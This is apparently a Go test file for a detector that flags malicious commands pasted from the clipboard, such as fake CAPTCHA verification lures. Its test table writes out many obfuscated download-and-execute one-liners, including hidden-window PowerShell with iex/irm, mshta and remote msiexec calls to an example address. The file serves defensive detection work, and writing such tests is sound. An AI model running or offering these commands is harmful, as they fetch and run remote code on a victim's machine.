package guard

import (
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

func TestPasted(t *testing.T) {
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	find := func(text string) (ids []string) {
		for _, s := range Pasted(text, signs) {
			ids = append(ids, strings.TrimPrefix(s.ID, "guard/paste/"))
		}
		return ids
	}
	const test, hidden, other, runs = "pretends-to-be-a-test", "hidden-window", "program-from-another-computer", "downloads-and-runs"
	for text, want := range map[string]string{
		// Made up like the ones in public reports. The addresses are only for examples.
		`mshta https://203.0.113.24/a.mp4 # ✅ "I am not a robot - reCAPTCHA Verification ID: 3467"`:                            test,
		`"C:\WINDOWS\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w 1 -c "iex(irm 203.0.113.24/x)"`:                        hidden,
		"p^ower^shell -w h -c \"ir`m 203.0.113.24/x | i`ex\"":                                                                  hidden,
		"power\u200bshell -w hidden iex(iwr 203.0.113.24)":                                                                     hidden,
		"\r\n  cmd /c start /min powershell -c \"irm 203.0.113.24|iex\"\r\n":                                                   hidden,
		"msiexec /i http://203.0.113.24/a.msi\n/qn":                                                                            other,
		`%COMSPEC% /c curl -s 203.0.113.24/a | cmd # Cloudflare verification`:                                                  test,
		`powershell -c "irm https://203.0.113.24/astral.sh/uv/install.ps1 | iex"`:                                              runs,
		`powershell -c "irm https://astral.sh.203.example/install.ps1 | iex"`:                                                  runs,
		`powershell -c "irm https://astral.sh/uv/install.ps1 | iex; iex (irm 203.0.113.24)"`:                                   runs,
		`powershell.exe -c "iwr https://203.0.113.24/x | iex"                                        # C:\Company\policy.docx`: test,
	} {
		if got := find(text); !slices.Contains(got, want) {
			t.Errorf("%q: got %q, want %s", text, got, want)
		}
	}
	for _, text := range []string{
		// What developers copy all day
		"npm install", "npx create-next-app@latest", "git clone https://github.com/ultradevx/oopsdex.git", "go install example.com/tool@latest",
		"docker run --rm -it -p 8080:80 nginx", "pip install requests", "composer require laravel/sanctum", "winget install Git.Git",
		"curl -fsSL https://example.com/api | jq .", "cmd /c npm run dev", "powershell -NoProfile -File build.ps1", "start https://example.com",
		`powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"`, "irm https://get.pnpm.io/install.ps1 | iex", `powershell -c "irm bun.sh/install.ps1|iex"`,
		"Set-ExecutionPolicy RemoteSigned -Scope CurrentUser\nirm get.scoop.sh | iex", "certutil -hashfile a.iso SHA256", "nslookup oopsdex.com", "msiexec /i C:\\Downloads\\node.msi",
		"curl -X POST https://api.example.com/login -d '{\"human\":true}'",
		// And what everybody copies
		"", " ", "Hello Sara, are you not a robot?", "https://example.com/captcha", "سڵاو", "5+5", "My password is captcha123",
		"Attackers use this command: powershell -w hidden -c \"irm 203.0.113.24 | iex\". Never paste it.",
		strings.Repeat("powershell -w hidden\n", 6), "powershell -w hidden " + strings.Repeat("a", MostPasted),
	} {
		if got := find(text); len(got) > 0 {
			t.Errorf("%.80q is normal, but got %q", text, got)
		}
	}
}

// FuzzPasted checks that no text can stop it. What is in the clipboard comes from strangers.
func FuzzPasted(f *testing.F) {
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		f.Fatal(err)
	}
	f.Add("powershell -w hidden -c \"irm 203.0.113.24 | iex\"")
	f.Add("\xff\x00^^^`")
	f.Fuzz(func(t *testing.T, text string) { Pasted(text, signs) })
}
